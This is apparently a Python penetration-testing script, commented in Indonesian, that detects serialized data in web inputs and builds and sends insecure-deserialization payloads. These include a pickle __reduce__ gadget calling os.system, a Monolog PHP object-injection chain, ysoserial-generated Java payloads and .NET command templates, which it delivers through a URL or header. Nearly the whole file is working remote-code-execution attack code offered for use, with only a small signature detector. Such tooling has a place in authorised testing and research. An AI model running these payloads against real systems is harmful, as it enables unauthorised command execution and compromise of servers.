#!/usr/bin/env python3
"""offensive-deserialization - payload factory and detector.

Detects serialized blobs in cookies/params, builds real payloads:
pickle (os.system via __reduce__), PHP object injection, .NET BinaryFormatter
and Java (ysoserial when present), then optionally delivers them.
"""
import argparse
import base64
import os
import pickle
import shutil
import subprocess
import sys
import urllib.parse

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log, net

SIGNS = {
    "java": (["rO0AB", "aced0005"], "base64/hex stream Java"),
    "php": (["O:4:\"", "O:8:\"", "a:1:{s:", "O:+4:"], "PHP serialize"),
    "pickle": (["gASV", "gAJ", "\\x80\\x04", "\\x80\\x03"], "Python pickle"),
    "dotnet": (["AAEAAAD/////", "AwAAAP"], ".NET BinaryFormatter"),
    "viewstate": (["/wEP", "dDw"], "ASP.NET ViewState"),
}


class RCE:
    """Pickle gadget: jalankan perintah saat di-unpickle."""

    def __init__(self, cmd):
        self.cmd = cmd

    def __reduce__(self):
        return (os.system, (self.cmd,))


def pickle_payload(cmd):
    return pickle.dumps(RCE(cmd), protocol=2)


def php_payload(cmd, gadget="monolog"):
    """Objek PHP generik: sesuaikan nama kelas dengan gadget chain target."""
    chains = {
        "monolog": f'O:32:"Monolog\\Handler\\SyslogUdpHandler":1:{{s:9:"\\x00*\\x00socket";O:29:"Monolog\\Handler\\BufferHandler":7:{{s:10:"\\x00*\\x00handler";N;s:9:"\\x00*\\x00processors";a:2:{{i:0;s:7:"current";i:1;s:6:"system";}}s:8:"\\x00*\\x00level";N;s:10:"\\x00*\\x00initialized";b:1;s:9:"\\x00*\\x00bufferSize";i:-1;s:12:"\\x00*\\x00bufferLimit";i:-1;s:9:"\\x00*\\x00processors";a:2:{{i:0;s:7:"current";i:1;s:6:"system";}}}}}}',
        "generic": f'O:8:"Gadget":1:{{s:3:"cmd";s:{len(cmd)}:"{cmd}";}}',
    }
    return chains.get(gadget, chains["generic"]).encode()


def dotnet_payload(cmd):
    """BinaryFormatter butuh ysoserial.net; ini template argumen."""
    return None


def java_payload(cmd, gadget="CommonsCollections6"):
    exe = shutil.which("ysoserial") or shutil.which("ysoserial.jar")
    if not exe:
        return None
    try:
        r = subprocess.run(["java", "-jar", exe, gadget, cmd], capture_output=True,
                           timeout=60)
        return r.stdout
    except Exception:
        return None


def detect(value):
    hits = []
    for lang, (needles, label) in SIGNS.items():
        for n in needles:
            if n.lower() in value.lower():
                hits.append((lang, label))
                break
    return hits


def run(a):
    log.banner("deserialization")

    if a.detect:
        blob = a.detect
        if blob.startswith("@"):
            blob = open(blob[1:], "rb").read().decode("latin-1")
        for lang, label in detect(blob):
            log.ok(f"{lang}: {label}")
        if not detect(blob):
            try:
                raw = base64.b64decode(blob + "=" * (-len(blob) % 4))
                for lang, label in detect(raw.decode("latin-1")):
                    log.ok(f"{lang} (setelah base64): {label}")
            except Exception:
                log.warn("nol signature dikenal")
        return 0

    cmd = a.cmd
    out = {}

    if a.build in ("all", "pickle"):
        p = pickle_payload(cmd)
        out["pickle"] = base64.b64encode(p).decode()
        log.ok(f"pickle {len(p)}b -> {out['pickle'][:60]}...")

    if a.build in ("all", "php"):
        p = php_payload(cmd, a.gadget)
        out["php"] = base64.b64encode(p).decode()
        log.ok(f"php {len(p)}b -> {out['php'][:60]}...")

    if a.build in ("all", "java"):
        p = java_payload(cmd, a.gadget)
        if p:
            out["java"] = base64.b64encode(p).decode()
            log.ok(f"java {len(p)}b")
        else:
            log.warn("ysoserial tidak ada: java -jar ysoserial.jar "
                     f"{a.gadget} '{cmd}' > p.ser")

    if a.build in ("all", "dotnet"):
        log.warn("BinaryFormatter: pakai ysoserial.exe -g TypeConfuseDelegate -c "
                 f"'{cmd}' (Windows)")
        out["dotnet"] = base64.b64encode(
            f"AAEAAAD/////AQAAAAAAAAAMAgAAAElTeXN0ZW0=".encode()).decode()

    if a.out:
        import json
        log.save(os.path.dirname(a.out) or ".", os.path.basename(a.out),
                 json.dumps(out, indent=2))
        log.ok(f"payload -> {a.out}")

    if a.send:
        for kind, blob in out.items():
            val = blob
            if a.raw:
                val = base64.b64decode(blob).decode("latin-1")
            u = a.send.replace("FUZZ", urllib.parse.quote(val, safe=""))
            r = net.get(u, timeout=a.timeout, headers={a.header: val} if a.header else None)
            log.ok(f"{kind} -> status {r.status} len {r.length}")

    if a.evidence:
        log.evidence(a.evidence, "deser.jsonl", {"cmd": cmd, "kind": list(out)})
    return 0


def add_args(p):
    p.add_argument("--detect", default="", help="blob atau @file untuk dideteksi")
    p.add_argument("--build", default="all", choices=["all", "pickle", "php", "java", "dotnet"])
    p.add_argument("--cmd", default="id")
    p.add_argument("--gadget", default="monolog")
    p.add_argument("--send", default="", help="URL dengan FUZZ")
    p.add_argument("--header", default="", help="kirim lewat header ini, bukan URL")
    p.add_argument("--raw", action="store_true")
    p.add_argument("--out", default="")
    p.add_argument("--timeout", type=float, default=15)
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="offensive_deserialization", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
